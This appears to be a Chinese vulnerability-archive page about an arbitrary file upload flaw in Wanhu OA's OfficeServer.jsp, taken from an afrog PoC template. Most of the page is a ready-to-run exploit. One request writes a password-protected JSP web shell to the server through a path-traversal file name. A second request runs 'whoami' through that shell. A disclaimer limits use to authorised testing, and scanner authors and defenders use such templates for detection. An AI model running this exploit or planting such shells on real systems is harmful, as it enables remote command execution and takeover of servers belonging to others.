---
title: 'wanhu-oa-officeserver-upload-file: 万户OA OfficeServer.jsp 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: 万户OA OfficeServer
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-officeserver-upload-file.yaml
biupoc_url: https://poc.biu.life/ti/CM06l3Kri9VQ3an4gdVRFP8ZghoZLHbNl-hKVKAteOvo93LA0nAqePrFXe0lo60FQGZ8f9vc2O4gHULkkUFvswtL8TXzX2sJjQf2w8moF1l7-vZ0B4Irfd8R1As31TbzGPq62wtgnRTQWA
references:
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%B8%87%E6%88%B7OA%20OfficeServer.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7-ezOFFICE-OA-officeserver.jsp%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www1.szu.edu.cn/nc/view.asp?id=290
- https://qkl.seebug.org/vuldb/ssvid-91443
- https://s4e.io/tools/wanhu-oa-arbitrary-file-upload
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/wanhu/wanhu-ezoffice-officeserver-fileupload.yaml
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20downloadhttp.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
---

# wanhu-oa-officeserver-upload-file: 万户OA OfficeServer.jsp 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CM06l3Kri9VQ3an4gdVRFP8ZghoZLHbNl-hKVKAteOvo93LA0nAqePrFXe0lo60FQGZ8f9vc2O4gHULkkUFvswtL8TXzX2sJjQf2w8moF1l7-vZ0B4Irfd8R1As31TbzGPq62wtgnRTQWA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：万户OA OfficeServer
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

万户OA 除了 /defaultroot/officeserverservlet 接口外的另一处接口 OfficeServer.jsp 同时也存在任意文件上传漏洞，导致攻击者可上传任意文件获取服务器权限

## PoC

```yaml
id: wanhu-oa-officeserver-upload-file

info:
  name: 万户OA OfficeServer.jsp 任意文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |
    万户OA 除了 /defaultroot/officeserverservlet 接口外的另一处接口 OfficeServer.jsp 同时也存在任意文件上传漏洞，导致攻击者可上传任意文件获取服务器权限
  reference: 
    - https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%B8%87%E6%88%B7OA%20OfficeServer.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md

set:
  hostname: request.url.host
rules:
  r0:
    request:
      raw: |
        POST /defaultroot/public/iWebOfficeSign/OfficeServer.jsp HTTP/1.1
        Host: {{hostname}}
        Content-Type: application/x-www-form-urlencoded

        DBSTEP V3.0     141             0               300             DBSTEP=REJTVEVQ
        OPTION=U0FWRUZJTEU=
        RECORDID=
        isDoc=dHJ1ZQ==
        moduleType=Z292ZG9jdW1lbnQ=
        FILETYPE={{base64("../../upload/html/osias.jsp")}}
        ABCCBANNNNN<% if("osias".equals(request.getParameter("pwd"))){ java.io.InputStream in = Runtime.getRuntime().exec(request.getParameter("i")).getInputStream(); int a = -1; byte[] b = new byte[2048]; out.print("<pre>"); while((a=in.read(b))!=-1){ out.println(new String(b)); } out.print("</pre>"); } %>
    expression: true
  r1:
    request:
      method: GET
      path: /defaultroot/upload/html/osias.jsp?pwd=osias&i=whoami
    expression: response.status == 200 && response.body.bcontains(b'ABCCBANNNNN') && response.body.bcontains(b'<pre>')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_wanhu-oa-officeserver-upload-file-万户oa-officeserver-jsp-任意文件上传漏洞.yaml`](../../pocs/2025/2025_wanhu-oa-officeserver-upload-file-万户oa-officeserver-jsp-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wanhu-oa-officeserver-upload-file.yaml
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%B8%87%E6%88%B7OA%20OfficeServer.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7-ezOFFICE-OA-officeserver.jsp%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www1.szu.edu.cn/nc/view.asp?id=290
- https://qkl.seebug.org/vuldb/ssvid-91443
- https://s4e.io/tools/wanhu-oa-arbitrary-file-upload
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/wanhu/wanhu-ezoffice-officeserver-fileupload.yaml
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20downloadhttp.jsp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
